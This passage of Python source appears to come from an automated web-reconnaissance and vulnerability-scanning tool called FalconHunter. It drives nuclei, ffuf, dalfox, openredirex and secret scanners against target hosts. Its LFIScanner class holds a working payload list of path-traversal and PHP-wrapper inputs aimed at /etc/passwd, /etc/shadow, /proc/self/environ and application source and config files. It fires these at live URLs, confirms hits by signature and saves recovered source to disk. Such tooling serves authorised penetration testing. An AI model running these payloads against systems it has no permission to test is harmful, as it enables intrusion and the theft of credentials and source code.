            logger.info(f"{color.GREEN}(+) depfusion: no claimable packages found{color.END}")

    def extract_js_data_with_mantra(self):
        """Extract secrets from JS files with mantra (heavy; opt-in). Output is
        written progressively, so a timeout still keeps partial results."""
        if not self.require("mantra") or not self.need_input(self.js_output, "mantra"):
            return
        timeout_s = 1200
        logger.info(f"{color.GREEN}[+] Mantra: processing {count_lines(self.js_output)} JS URL(s) "
                    f"(timeout {timeout_s // 60}m){color.END}")
        self.run("mantra", [], stdin=self.js_output, stdout=self.mantra_output, timeout=timeout_s)
        if has_data(self.mantra_output):
            logger.info(f"{color.GREEN}[+] Mantra findings → {self.mantra_output} "
                        f"({count_lines(self.mantra_output)} lines){color.END}")
        else:
            logger.info(f"{color.SKY_BLUE}(-) Mantra: no findings extracted{color.END}")


class Nuclei(Module):
    """Run nuclei against alive hosts (templates) and collected URLs (DAST)"""

    def __init__(self, domains, output_file, config=None):
        super().__init__(output_file)
        self.domains = domains
        cfg = config or {}
        self.rate_args = ["-rl", str(cfg.get("rate_limit", 150)),
                          "-bs", str(cfg.get("bulk_size", 25)),
                          "-c", str(cfg.get("concurrency", 10))]
        self._templates_updated = False

    def _update_templates(self):
        if self._templates_updated:
            return
        self._templates_updated = True
        logger.info(f"{color.GREEN}(+) Updating nuclei templates{color.END}")
        self.run("nuclei", ["-update-templates", "-silent"], timeout=120)

    def basic_nuclei(self):
        """critical/high/medium findings for targeted tags on alive hosts"""
        hosts = self.path("hosts", "alive-hosts.txt")
        if not self.require("nuclei") or not self.need_input(hosts, "nuclei"):
            return
        self._update_templates()
        logger.info(f"{color.GREEN}(+) Nuclei active scanning{color.END}")
        self.run("nuclei", [
            "-l", hosts, "-o", self.path("vuln", "nuclei-output.txt"),
            "-severity", "critical,high,medium",
            "-tags", "exposure,misconfiguration,default-login,takeover,cve,exposed-panels,network,token-spray",
            "-retries", "2", *self.rate_args,
        ], timeout=3600)

    def dast_nuclei(self):
        urls = self.path("urls", "all-urls.txt")
        if not self.require("nuclei") or not self.need_input(urls, "nuclei DAST"):
            return
        self._update_templates()
        logger.info(f"{color.GREEN}(+) Nuclei DAST scanning{color.END}")
        self.run("nuclei", ["-l", urls, "-dast", "-o", self.path("vuln", "nuclei-dast-output.txt"),
                            *self.rate_args], timeout=3600)


class DirFuzzer(Module):
    """Directory fuzzing of alive hosts with ffuf"""

    def __init__(self, output_file, wordlist, threads=40, timeout=10,
                 match_codes="200,204,301,302,307,401,403"):
        super().__init__(output_file)
        self.wordlist = wordlist
        self.threads = threads
        self.timeout = timeout
        self.match_codes = match_codes

    def fuzz(self):
        hosts_file = self.path("hosts", "alive-hosts.txt")
        output = self.path("vuln", "ffuf-output.txt")
        if not self.require("ffuf") or not self.need_input(hosts_file, "ffuf"):
            return
        wordlist = os.path.expanduser(self.wordlist or "~/Tools/wordlists/ffuf-common.txt")
        if not os.path.isfile(wordlist):
            logger.warning(f"{color.RED}(-) Wordlist not found: {wordlist}, skipping directory fuzzing{color.END}")
            return
        logger.info(f"{color.GREEN}(+) Directory fuzzing with ffuf (parallel, max 3 hosts){color.END}")

        def _fuzz(host):
            logger.info(f"{color.SKY_BLUE}(+) ffuf -> {host}{color.END}")
            hits = self.ffuf_host(host, wordlist, self.match_codes,
                                  ["-t", str(self.threads), "-timeout", str(self.timeout)])
            if not hits:
                return ""
            lines = [f"{r['url']} [Status: {r['status']}, Size: {r['length']}, "
                     f"Words: {r['words']}, Lines: {r['lines']}]" for r in hits]
            return f"# {host}\n" + "\n".join(lines) + "\n\n"

        with concurrent.futures.ThreadPoolExecutor(max_workers=3) as ex:
            blocks = list(ex.map(_fuzz, read_lines(hosts_file)))
        with open(output, "w", encoding="utf-8") as f:
            f.writelines(blocks)
        logger.info(f"{color.GREEN}(+) Directory fuzzing completed, results saved to {output}{color.END}")
        _separator()


class CorsScanner(Module):
    """CORS misconfiguration scan of alive hosts with corsy"""

    def scan(self):
        hosts = self.path("hosts", "alive-hosts.txt")
        output = self.path("vuln", "cors.txt")
        if not self.need_input(hosts, "CORS scan"):
            return
        logger.info(f"{color.GREEN}(+) Running CORS misconfiguration scan{color.END}")
        if self.run("corsy", ["-i", hosts, "-o", output], timeout=1800) is not None:
            logger.info(f"{color.GREEN}(+) CORS scan completed, results saved to {output}{color.END}")
        _separator()


class CrlfScanner(Module):
    """CRLF injection scan of collected URLs with crlfuzz"""

    def scan(self):
        urls = self.path("urls", "all-urls.txt")
        output = self.path("vuln", "crlf.txt")
        if not self.need_input(urls, "CRLF scan"):
            return
        logger.info(f"{color.GREEN}(+) Running CRLF injection scan{color.END}")
        if self.run("crlfuzz", ["-l", urls, "-o", output], timeout=1800) is not None:
            logger.info(f"{color.GREEN}(+) CRLF scan completed, results saved to {output}{color.END}")
        _separator()


class DirectoryFuzzer(Module):
    """Directory and path discovery with dirsearch"""

    def __init__(self, output_file, wordlist="", threads=25,
                 extensions="php,html,js,txt,json,xml,bak,zip"):
        super().__init__(output_file)
        self.wordlist = wordlist
        self.threads = threads
        self.extensions = extensions

    def fuzz(self):
        hosts = self.path("hosts", "alive-hosts.txt")
        output = self.path("vuln", "dirsearch-output.txt")
        if not self.need_input(hosts, "dirsearch"):
            return
        logger.info(f"{color.GREEN}(+) Directory discovery with dirsearch{color.END}")
        cmd = ["-l", hosts, "-t", str(self.threads), "-e", self.extensions,
               "--format", "plain", "-o", output]
        wordlist = os.path.expanduser(self.wordlist) if self.wordlist else ""
        if wordlist and os.path.isfile(wordlist):
            cmd += ["-w", wordlist]
        if self.run("dirsearch", cmd, timeout=3600) is not None:
            logger.info(f"{color.GREEN}(+) dirsearch completed, results saved to {output}{color.END}")
        _separator()


class FourOhThreeBypasser(Module):
    """Attempt 403 bypasses on alive hosts with bypass-403"""

    def bypass(self):
        hosts = self.path("hosts", "alive-hosts.txt")
        output = self.path("vuln", "403-bypass.txt")
        if not self.require("bypass-403") or not self.need_input(hosts, "403 bypass"):
            return
        logger.info(f"{color.GREEN}(+) Running 403 bypass checks{color.END}")
        results = []
        for host in read_lines(hosts):
            logger.info(f"{color.SKY_BLUE}(+) bypass-403 -> {host}{color.END}")
            p = self.run("bypass-403", [host, "/"], stdout="capture", timeout=120)
            if p and p.stdout and p.stdout.strip():
                results.append(f"# {host}\n{p.stdout.decode(errors='replace')}\n")
        if results:
            with open(output, "w", encoding="utf-8") as f:
                f.writelines(results)
        logger.info(f"{color.GREEN}(+) 403 bypass completed, results saved to {output}{color.END}")
        _separator()


class ApiDiscovery(Module):
    """API endpoint discovery on alive hosts; kiterunner (kr) if installed, else ffuf"""

    def __init__(self, output_file, wordlist=""):
        super().__init__(output_file)
        self.wordlist = os.path.expanduser(wordlist) if wordlist else ""

    def discover(self):
        hosts = self.path("hosts", "alive-hosts.txt")
        output = self.path("vuln", "api-endpoints.txt")
        if not self.need_input(hosts, "API discovery"):
            return
        if tool_path("kr"):
            logger.info(f"{color.GREEN}(+) Running API discovery with kiterunner{color.END}")
            routes = ["-w", self.wordlist] if os.path.isfile(self.wordlist) else ["-A=apiroutes-210228:20000"]
            self.run("kr", ["scan", hosts, *routes], stdout=output, timeout=1800)
        elif tool_path("ffuf"):
            wordlist = self.wordlist or os.path.expanduser("~/Tools/wordlists/api-endpoints.txt")
            if not os.path.isfile(wordlist):
                logger.warning(f"{color.RED}(-) No API wordlist found for ffuf, skipping API discovery{color.END}")
                return
            logger.info(f"{color.GREEN}(+) Running API discovery with ffuf{color.END}")
            with open(output, "w", encoding="utf-8") as f:
                for host in read_lines(hosts):
                    hits = self.ffuf_host(host, wordlist, "200,201,204,301,302,401,403,405", timeout=600)
                    if hits:
                        f.write(f"# {host}\n")
                        f.writelines(f"{r['url']} [Status: {r['status']}, Size: {r['length']}]\n" for r in hits)
                        f.write("\n")
        else:
            logger.warning(f"{color.RED}(-) Neither kr nor ffuf found in PATH, skipping API discovery{color.END}")
            return
        logger.info(f"{color.GREEN}(+) API discovery completed, results saved to {output}{color.END}")
        _separator()


class DalfoxScanner(Module):
    """Test gf-xss URLs with dalfox"""

    def scan(self):
        xss_params = self.path("urls", "gf-xss.txt")
        output = self.path("vuln", "dalfox-xss.txt")
        if not self.require("dalfox") or not self.need_input(xss_params, "dalfox"):
            return
        logger.info(f"{color.GREEN}(+) Testing XSS parameters with dalfox{color.END}")
        self.run("dalfox", ["file", xss_params, "--skip-bav", "-o", output], timeout=3600)
        if has_data(output):
            logger.info(f"{color.RED}[!] dalfox: {count_lines(output)} XSS finding(s) → {output}{color.END}")
        else:
            logger.info(f"{color.GREEN}(+) dalfox: no XSS confirmed{color.END}")
        _separator()


class OpenRedirectScanner(Module):
    """Test redirect parameters with openredirex"""

    # Hosts openredirex's built-in payloads redirect to.
    PAYLOAD_HOSTS = ("example.com", "google.com")
    _ANSI = re.compile(r"\x1b\[[0-9;]*m")

    @classmethod
    def _is_payload_host(cls, url):
        host = (urlparse(url).hostname or "").lower()
        return any(host == h or host.endswith("." + h) for h in cls.PAYLOAD_HOSTS)

    def scan(self):
        redirect_params = self.path("urls", "gf-redirect.txt")
        all_urls = self.path("urls", "all-urls.txt")
        output = self.path("vuln", "open-redirects.txt")
        src = redirect_params if has_data(redirect_params) else (all_urls if has_data(all_urls) else None)
        if not src:
            logger.warning(f"{color.RED}(-) No URL file for openredirex, skipping{color.END}")
            return
        if not self.require("openredirex"):
            return

        # One URL per endpoint + parameter-name set; openredirex itself swaps
        # every parameter value for each of its payloads.
        fd, url_list = tempfile.mkstemp(suffix=".txt")
        fd_out, raw_out = tempfile.mkstemp(suffix=".txt")
        os.close(fd_out)
        try:
            seen = set()
            with os.fdopen(fd, "w", encoding="utf-8") as fout:
                for url in read_lines(src):
                    p = urlparse(url)
                    names = tuple(sorted(parse_qs(p.query, keep_blank_values=True)))
                    key = (p.netloc.lower(), p.path, names)
                    if names and key not in seen:
                        seen.add(key)
                        fout.write(url + "\n")
            if not seen:
                logger.info(f"{color.SKY_BLUE}(-) No parameterised URLs for openredirex, skipping{color.END}")
                return
            logger.info(f"{color.GREEN}(+) Testing open redirects with openredirex ({len(seen)} endpoint(s)){color.END}")
            # openredirex reads URLs on stdin; it has no -l flag.
            p = self.run("openredirex", [], stdin=url_list, stdout=raw_out, timeout=1800)
            if p is None:
                return
            if p.returncode != 0:
                logger.warning(f"{color.RED}(-) openredirex failed (exit {p.returncode}); "
                               f"see logs/openredirex.log{color.END}")
                return

            # openredirex prints every redirect it sees; keep only chains that
            # actually reach a payload host from a different origin.
            hits = []
            with open(raw_out, "r", encoding="utf-8", errors="replace") as f:
                for line in f:
                    line = self._ANSI.sub("", line).strip()
                    if " redirects to " not in line:
                        continue
                    tested, chain = line.split(" redirects to ", 1)
                    tested = tested.split("] ", 1)[-1]
                    if self._is_payload_host(tested):
                        continue
                    if any(self._is_payload_host(u) for u in chain.split(" --> ")[1:]):
                        hits.append(line)
        finally:
            os.unlink(url_list)
            os.unlink(raw_out)

        if hits:
            with open(output, "w", encoding="utf-8") as f:
                f.write("\n".join(hits) + "\n")
            logger.info(f"{color.RED}[!] openredirex: {len(hits)} open redirect(s) → {output}{color.END}")
        else:
            logger.info(f"{color.GREEN}(+) openredirex: no open redirects found{color.END}")
        _separator()


class SecretScanner(Module):
    """Extract secrets from JS files (secretfinder) and scan results (trufflehog)"""

    def secretfinder(self):
        js_file = self.path("urls", "js-files.txt")
        output = self.path("vuln", "secrets.txt")
        if not self.require("secretfinder") or not self.need_input(js_file, "secretfinder"):
            return
        logger.info(f"{color.GREEN}(+) Running secretfinder on JS files (parallel){color.END}")

        def _scan(url):
            p = self.run("secretfinder", ["-i", url, "-o", "cli"], stdout="capture", timeout=30)
            out = p.stdout.decode(errors="replace").strip() if p and p.stdout else ""
            return f"# {url}\n{out}\n" if out else None

        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
            findings = [r for r in ex.map(_scan, read_lines(js_file)) if r]
        if findings:
            with open(output, "w", encoding="utf-8") as f:
                f.writelines(findings)
            logger.info(f"{color.RED}[!] secretfinder: {len(findings)} JS file(s) with secrets → {output}{color.END}")
        else:
            logger.info(f"{color.GREEN}(+) secretfinder: no secrets found in JS files{color.END}")
        _separator()

    def trufflehog(self):
        output = self.path("vuln", "trufflehog.txt")
        if not self.require("trufflehog"):
            return
        logger.info(f"{color.GREEN}(+) Running trufflehog on scan results directory{color.END}")
        # Write outside the scanned directory so trufflehog never reads its own output.
        fd, tmp = tempfile.mkstemp(suffix=".jsonl")
        os.close(fd)
        try:
            self.run("trufflehog", ["filesystem", self.output_file, "--json", "--no-update"],
                     stdout=tmp, timeout=600)
            if has_data(tmp):
                shutil.copyfile(tmp, output)
                logger.info(f"{color.RED}[!] trufflehog: {count_lines(output)} secret(s) found → {output}{color.END}")
            else:
                logger.info(f"{color.GREEN}(+) trufflehog: no secrets found{color.END}")
        finally:
            os.unlink(tmp)


class LFIScanner:
    """Test extracted LFI-candidate URLs for path traversal and local file inclusion.

    Detection modes:
      * signature  — body contains a known disclosure marker (high confidence)
      * diff       — response length diverges from a baseline probe by >=200 bytes
                     AND >=20% with status unchanged (medium confidence)

    Extras:
      * Targets only suspect param names (file/page/template/...) — falls back
        to all params if none match.
      * When payload is php://filter/...base64-encode, auto-decodes the response
        body and saves recovered source to vuln/lfi-source/.
      * Writes vuln/lfi-findings.jsonl with full evidence per hit, plus the flat
        vuln/lfi-traversal.txt (high-confidence URLs only) for back-compat.
    """

    # Param names commonly associated with file-include sinks. Matches the
    # gf-lfi filtering used upstream.
    SUSPECT_PARAMS = {
        "file", "files", "filename", "filepath",
        "page", "pages", "pg",
        "path", "dir", "folder", "location",
        "template", "tpl", "theme", "style",
        "include", "inc", "require",
        "view", "show", "display", "render",
        "doc", "document", "pdf", "txt",
        "load", "read", "fetch", "get",
        "img", "image", "photo", "avatar", "icon",
        "cat", "type", "lang", "locale",
        "src", "source", "url", "uri",
        "name", "module", "action",
    }

    PAYLOADS = [
        # Classic traversal (depth variants)
        "../../../../etc/passwd",
        "../../../etc/passwd",
        "../../etc/passwd",
        "../../../../../etc/passwd",
        # URL-encoded
        "..%2F..%2F..%2F..%2Fetc%2Fpasswd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        # Double-encoded
        "..%252F..%252F..%252Fetc%252Fpasswd",
        # Null-byte (legacy PHP)
        "../../../../etc/passwd%00",
        "../../../../etc/passwd%00.jpg",
        # Filter bypasses
        "....//....//....//etc/passwd",
        "....\\/....\\/etc/passwd",
        "..//..//..//etc/passwd",
        "..;/..;/..;/etc/passwd",
        # UTF-8 / Unicode overlong
        "..%c0%af..%c0%afetc/passwd",
        "%c0%2e%c0%2e/%c0%2e%c0%2e/etc/passwd",
        # Absolute paths
        "/etc/passwd",
        "file:///etc/passwd",
        # PHP wrappers (source disclosure)
        "php://filter/convert.base64-encode/resource=/etc/passwd",
        "php://filter/read=convert.base64-encode/resource=../../../etc/passwd",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/convert.base64-encode/resource=../index.php",
        "php://filter/convert.base64-encode/resource=../../config.php",
        "expect://id",
        # Windows
        "..\\..\\..\\..\\windows\\win.ini",
        "..%5C..%5C..%5Cwindows%5Cwin.ini",
        "C:/windows/win.ini",
        "C:\\windows\\win.ini",
        # /proc & /etc variants
        "../../../../proc/self/environ",
        "../../../../proc/self/cmdline",
        "../../../../proc/self/status",
        "../../../../proc/version",
        "../../../../etc/shadow",
        "../../../../etc/hosts",
        "../../../../etc/issue",
        # Java / Spring
        "../../../../WEB-INF/web.xml",
        "../../../../WEB-INF/classes/application.properties",
    ]

    SUCCESS_SIGNATURES = [
        # *nix /etc/passwd & shadow
        b"root:x:0:0",
        b"root:!:",
        b"daemon:x:",
        b"nobody:x:",
        b"bin:x:",
        b"mail:x:",
        b"sshd:x:",
        b"/bin/bash",
        b"/bin/sh",
        b"/sbin/nologin",
        # Windows ini
        b"[boot loader]",
        b"[fonts]",
        b"for 16-bit app support",
        # PHP source
        b"<?php",
        b"<?=",
        # expect://id output, e.g. "uid=33(www-data) gid=33(www-data)"
        b") gid=",
        # /proc
        b"PATH=/",
        b"Linux version",
        # Java
        b"<web-app",
        b"<servlet-class>",
        b"spring.datasource",
        b"db.password=",
        # Generic binary ELF magic
        b"\x7fELF",
    ]

    BASELINE_MARKER       = "FALCONHUNTER_BASELINE_PROBE_X"
    USER_AGENT            = "Mozilla/5.0 (FalconHunter LFIScanner)"
    LEN_DELTA_ABS_MIN     = 200
    LEN_DELTA_REL_MIN     = 0.20
    MAX_BODY_BYTES        = 256 * 1024
    SNIPPET_CONTEXT_CHAR  = 80

    _BASE64_BODY_RE       = re.compile(rb"^[A-Za-z0-9+/=\r\n\s]+$")
    _BASE64_RUN_RE        = re.compile(rb"[A-Za-z0-9+/=]{40,}")
    _SAFE_NAME_RE         = re.compile(r"[^A-Za-z0-9._-]+")

    def __init__(self, output_file: str, threads: int = 20, timeout: int = 10):
        self.output_file = output_file
        self.threads     = threads
        self.timeout     = timeout
        self.lfi_urls    = os.path.join(output_file, "vuln", "lfi-urls.txt")
        self.out_file    = os.path.join(output_file, "vuln", "lfi-traversal.txt")
        self.jsonl_file  = os.path.join(output_file, "vuln", "lfi-findings.jsonl")
        self.dump_dir    = os.path.join(output_file, "vuln", "lfi-source")

        session = requests.Session()
        adapter = HTTPAdapter(max_retries=Retry(total=2, backoff_factor=0.3,
                                                status_forcelist=(500, 502, 503, 504)))
        session.mount("https://", adapter)
        session.mount("http://", adapter)
        self.session = session

    # ------------------------------------------------------------------
    def _target_params(self, qs: dict) -> list:
        """Prefer params whose names look like file-include sinks; fall back to all."""
        suspects = [k for k in qs if k.lower() in self.SUSPECT_PARAMS]
        return suspects if suspects else list(qs.keys())

    # ------------------------------------------------------------------
    def _safe_host_fragment(self, url: str) -> str:
        try:
            parsed = urlparse(url)
            frag = (parsed.netloc + parsed.path)
        except Exception:
            frag = "unknown"
        frag = self._SAFE_NAME_RE.sub("_", frag)
        return frag[:120].strip("_") or "unknown"

    # ------------------------------------------------------------------
    def _snippet_around(self, body: bytes, sig: bytes) -> str:
        idx = body.find(sig)
        if idx < 0:
            return ""
        start = max(0, idx - self.SNIPPET_CONTEXT_CHAR)
        end   = min(len(body), idx + len(sig) + self.SNIPPET_CONTEXT_CHAR)
        try:
            text = body[start:end].decode("utf-8", errors="replace")
        except Exception:
            text = ""
        return text.replace("\n", " ").replace("\r", " ").strip()

    # ------------------------------------------------------------------
    def _try_decode_php_filter(self, payload: str, body: bytes, url: str, param: str) -> str:
        """If payload uses php://filter base64 and body decodes to plausible
        source, save it and return the dump path."""
        if "php://filter" not in payload or "base64-encode" not in payload:
            return ""
        cleaned = body.strip()
        if len(cleaned) < 40:
            return ""
        if not self._BASE64_BODY_RE.match(cleaned):
            # Try to extract a long base64-ish run if wrapped in HTML
            matches = self._BASE64_RUN_RE.findall(body)
            if not matches:
                return ""
            cleaned = max(matches, key=len)
        cleaned = cleaned.replace(b"\n", b"").replace(b"\r", b"").replace(b" ", b"")
        try:
            decoded = base64.b64decode(cleaned, validate=False)
        except Exception:
            try:
                decoded = base64.urlsafe_b64decode(cleaned + b"=" * (-len(cleaned) % 4))
            except Exception:
                return ""
        # Plausibility check — PHP source or config-ish
        if not any(m in decoded for m in (b"<?php", b"<?=", b"define(", b"function ", b"class ")):
            return ""
        os.makedirs(self.dump_dir, exist_ok=True)
        safe_payload = self._SAFE_NAME_RE.sub("_", payload)[:80]
        dump_path = os.path.join(
            self.dump_dir,
            f"{self._safe_host_fragment(url)}__{param}__{safe_payload}.txt",
        )
        try:
            with open(dump_path, "wb") as f:
                f.write(decoded)
        except Exception:
            return ""
        return dump_path

    # ------------------------------------------------------------------
    @staticmethod
    def _with_param(url: str, param: str, raw_value: str) -> str:
        """Set `param` to `raw_value` verbatim. urlencode() would re-encode the
        payload (%2F -> %252F, %00 -> %2500), breaking every encoded variant."""
        parsed = urlparse(url)
        qs = parse_qs(parsed.query, keep_blank_values=True)
        parts = []
        for k, vs in qs.items():
            if k == param:
                parts.append(f"{quote(k, safe='')}={raw_value}")
            else:
                parts.append(urlencode({k: vs}, doseq=True))
        return urlunparse(parsed._replace(query="&".join(parts)))

    # ------------------------------------------------------------------
    def _fetch_baseline(self, url: str, param: str):
        """GET url with `param` set to a benign marker. Returns {status, length, body} or None."""
        probe = self._with_param(url, param, self.BASELINE_MARKER)
        try:
            resp = self.session.get(
                probe,
                timeout=self.timeout,
                verify=False,
                allow_redirects=True,
                headers={"User-Agent": self.USER_AGENT},
            )
            body = resp.content[: self.MAX_BODY_BYTES]
            return {"status": resp.status_code, "length": len(body), "body": body}
        except Exception:
            return None

    # ------------------------------------------------------------------
    def _inject_and_check(self, url: str, param: str, payload: str, baseline) -> dict | None:
        """Send one (url, param, payload) request; return a hit dict or None."""
        injected = self._with_param(url, param, payload)

        try:
            resp = self.session.get(
                injected,
                timeout=self.timeout,
                verify=False,
                allow_redirects=True,
                headers={"User-Agent": self.USER_AGENT},
            )
            body = resp.content[: self.MAX_BODY_BYTES]
        except Exception:
            return None

        hit = {
            "url": injected,
            "param": param,
            "payload": payload,
            "detection": "",
            "confidence": "",
            "status": resp.status_code,
            "length": len(body),
            "length_delta_vs_baseline": (len(body) - baseline["length"]) if baseline else 0,
        }

        # 1) PHP wrapper source disclosure — try decode FIRST, since base64
        # responses contain no plaintext signatures.
        if "php://filter" in payload and "base64-encode" in payload:
            dump = self._try_decode_php_filter(payload, body, url, param)
            if dump:
                hit.update({
                    "detection": "signature",
                    "confidence": "high",
                    "signature_matched": "php://filter source disclosure",
                    "source_dump_file": dump,
                })
                return hit

        # 2) Signature match (high confidence). Ignore signatures the page already
        # contains without the payload (docs pages showing /bin/bash, etc).
        baseline_body = baseline["body"] if baseline else b""
        for sig in self.SUCCESS_SIGNATURES:
            if sig in body and sig not in baseline_body:
                hit.update({
                    "detection": "signature",
                    "confidence": "high",
                    "signature_matched": sig.decode("latin-1", errors="replace"),
                    "snippet": self._snippet_around(body, sig),
                })
                # Bonus: if php://filter payload also matched a signature, dump source too.
                dump = self._try_decode_php_filter(payload, body, url, param)
                if dump:
                    hit["source_dump_file"] = dump
                    hit["signature_matched"] += " (+source dump)"
                return hit

        # 3) Diff-based anomaly (medium confidence). 2xx only, status must hold.
        if not baseline:
            return None
        if resp.status_code < 200 or resp.status_code >= 300:
            return None
        if baseline["status"] != resp.status_code:
            return None
        abs_delta = abs(hit["length_delta_vs_baseline"])
        rel = abs_delta / max(baseline["length"], 1)
        if abs_delta >= self.LEN_DELTA_ABS_MIN and rel >= self.LEN_DELTA_REL_MIN:
            hit.update({"detection": "diff", "confidence": "medium"})
            return hit
        return None

    # ------------------------------------------------------------------
    def _test_url(self, url: str) -> list:
        """Returns a list of hit dicts (one per param at most)."""
        parsed = urlparse(url)
        qs = parse_qs(parsed.query, keep_blank_values=True)
        if not qs:
            return []
        params = self._target_params(qs)
        hits = []
        for param in params:
            baseline = self._fetch_baseline(url, param)
            param_hit = None
            for payload in self.PAYLOADS:
                h = self._inject_and_check(url, param, payload, baseline)
                if not h:
                    continue
                # Prefer signature hits over diff hits
                if param_hit is None or (h["confidence"] == "high" and param_hit["confidence"] != "high"):
                    param_hit = h
                if h["confidence"] == "high":
                    break
            if param_hit:
                hits.append(param_hit)
        return hits

    # ------------------------------------------------------------------
    def scan(self):
        if not os.path.isfile(self.lfi_urls):
            logger.warning(
                f"{color.RED}(-) LFI scanner: {self.lfi_urls} not found — "
                f"run URL collection first{color.END}"
            )
            return

        # Dedupe by endpoint + param names: gf output often holds thousands of
        # copies of one endpoint differing only in values, each costing
        # len(PAYLOADS) requests per param.
        urls, seen = [], set()
        with open(self.lfi_urls, "r", encoding="utf-8", errors="replace") as fh:
            for l in fh:
                u = l.strip()
                if not u:
                    continue
                p = urlparse(u)
                key = (p.netloc.lower(), p.path,
                       tuple(sorted(parse_qs(p.query, keep_blank_values=True))))
                if key not in seen:
                    seen.add(key)
                    urls.append(u)

        if not urls:
            logger.info(f"{color.GREEN}(+) LFI scanner: no candidate URLs to test{color.END}")
            return

        logger.info(
            f"{color.BLUE}[*] LFI scanner: testing {len(urls)} URL(s) "
            f"with {len(self.PAYLOADS)} payloads (signature + diff)...{color.END}"
        )

        all_hits = []
        with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as ex:
            futures = {ex.submit(self._test_url, u): u for u in urls}
            for fut in tqdm(
                concurrent.futures.as_completed(futures),
                total=len(futures),
                desc="LFI scan",
                unit="url",
            ):
                try:
                    all_hits.extend(fut.result())
                except Exception as e:
                    logger.debug(f"LFI test_url failed: {e}")

        os.makedirs(os.path.dirname(self.out_file), exist_ok=True)

        # Flat URL list — high-confidence (signature) hits only.
        flat = [h["url"] for h in all_hits if h["confidence"] == "high"]
        with open(self.out_file, "w", encoding="utf-8") as fh:
            fh.write("\n".join(flat) + ("\n" if flat else ""))

        # JSONL — every hit with full evidence.
        with open(self.jsonl_file, "w", encoding="utf-8") as jf:
            for h in all_hits:
                jf.write(json.dumps(h, ensure_ascii=False) + "\n")

        high   = sum(1 for h in all_hits if h["confidence"] == "high")
        medium = sum(1 for h in all_hits if h["confidence"] == "medium")
        dumps  = sum(1 for h in all_hits if h.get("source_dump_file"))

        if high or medium:
            logger.info(
                f"{color.RED}[!] LFI: {high} high-confidence, {medium} diff-anomaly hits "
                f"→ {self.out_file} (details: {self.jsonl_file}){color.END}"
            )
            if dumps:
                logger.info(
                    f"{color.RED}[!] LFI: {dumps} PHP source dump(s) → {self.dump_dir}{color.END}"
                )
        else:
            logger.info(f"{color.GREEN}(+) LFI scanner: no vulnerabilities confirmed{color.END}")


class TelegramNotify:
    def __init__(self, telegram_token, telegram_chat_id,
                 discord_webhook="", slack_webhook="",
                 timeout=5, max_retries=3):
        """
        Multi-channel notifier: Telegram, Discord, and Slack.

        Args:
            telegram_token (str): Telegram bot token
            telegram_chat_id (str): Telegram chat ID
            discord_webhook (str): Discord webhook URL (optional)
            slack_webhook (str): Slack webhook URL (optional)
            timeout (int): Request timeout seconds
            max_retries (int): Number of retries for transient errors
        """
        self.token           = telegram_token
        self.chat_id         = telegram_chat_id
        self.discord_webhook = discord_webhook
        self.slack_webhook   = slack_webhook
        self.timeout         = timeout

        # Session with retries to mitigate transient network errors
        self.session = requests.Session()
        retries = Retry(
            total=max_retries,
            backoff_factor=0.5,
            status_forcelist=(429, 500, 502, 503, 504),
            allowed_methods=frozenset(["GET", "POST"]),
        )
        adapter = HTTPAdapter(max_retries=retries)
        self.session.mount("https://", adapter)
        self.session.mount("http://", adapter)

    def notify_telegram(self, token=None, chat_id=None, message=""):
        """Send Telegram notification safely (no exceptions raised to caller)"""
        token   = token   or self.token
        chat_id = chat_id or self.chat_id

        _placeholders = {"your_bot_token", "your_chat_id", "YOUR_BOT_TOKEN", "YOUR_CHAT_ID"}
        if not token or not chat_id or token in _placeholders or chat_id in _placeholders:
            logger.debug("Telegram not configured (placeholder or empty); skipping notification.")
            return

        url     = f"https://api.telegram.org/bot{token}/sendMessage"
        payload = {"chat_id": chat_id, "text": message, "parse_mode": "HTML"}

        try:
            response = self.session.post(url, json=payload, timeout=self.timeout)
            if not response.ok:
                logger.warning(f"Telegram notify failed: {response.status_code} - {response.text}")
        except requests.RequestException as e:
            # requests errors embed the URL, which contains the bot token.
            logger.warning(f"Telegram notify failed (non-fatal): {str(e).replace(token, '***')}")

    def notify_discord(self, message=""):
        """Send Discord webhook notification"""
        if not self.discord_webhook or self.discord_webhook in ("", "your_discord_webhook"):
            return
        try:
            self.session.post(
                self.discord_webhook,
                json={"content": message},
                timeout=self.timeout,
            )
        except requests.RequestException as e:
            logger.warning(f"Discord notify failed (non-fatal): {e}")

    def notify_slack(self, message=""):
        """Send Slack webhook notification"""
        if not self.slack_webhook or self.slack_webhook in ("", "your_slack_webhook"):
            return
        try:
            self.session.post(
                self.slack_webhook,
                json={"text": message},
                timeout=self.timeout,
            )
        except requests.RequestException as e:
            logger.warning(f"Slack notify failed (non-fatal): {e}")

    def notify(self, token=None, chat_id=None, message=""):
        """Send to all configured channels (Telegram + Discord + Slack)"""
        self.notify_telegram(token, chat_id, message)
        self.notify_discord(message)
        self.notify_slack(message)


class Cleanup:
    """Remove empty files and directories from the output directory"""

    def __init__(self, output_file, config):
        self.output_file = output_file
        cfg = config.get("cleanup", {})
        self.remove_empty_files = cfg.get("remove_empty_files", True)
        self.remove_empty_dirs = cfg.get("remove_empty_dirs", True)

    def cleanup(self):
        logger.info(f"{color.GREEN}[+] Cleaning up empty files and directories{color.END}")
        if self.remove_empty_files:
            self._remove_empty_files()
        if self.remove_empty_dirs:
            self._remove_empty_dirs()
        logger.info(f"{color.GREEN}[+] Cleanup completed{color.END}")

    def _remove_empty_files(self):
        for root, _, files in os.walk(self.output_file):
            for file in files:
                file_path = os.path.join(root, file)
                try:
                    if os.path.getsize(file_path) == 0:
                        os.remove(file_path)
                        logger.debug(f"Removed empty file: {file_path}")
                except OSError as e:
                    logger.error(f"Failed to remove {file_path}: {e}")

    def _remove_empty_dirs(self):
        for root, dirs, _ in os.walk(self.output_file, topdown=False):
            for dir_name in dirs:
                dir_path = os.path.join(root, dir_name)
                try:
                    if not os.listdir(dir_path):
                        os.rmdir(dir_path)
                        logger.debug(f"Removed empty directory: {dir_path}")
                except OSError as e:
                    logger.error(f"Failed to remove {dir_path}: {e}")


_DEFAULT_CONFIG = {
    "telegram": {"token": "", "chat_id": ""},
    "cleanup": {"enabled": True, "remove_empty_files": True, "remove_empty_dirs": True},
}


def load_config(config_path="config.yaml"):
    """Load configuration from YAML file"""
    try:
        with open(config_path, "r") as f:
            config = yaml.safe_load(f)
    except FileNotFoundError:
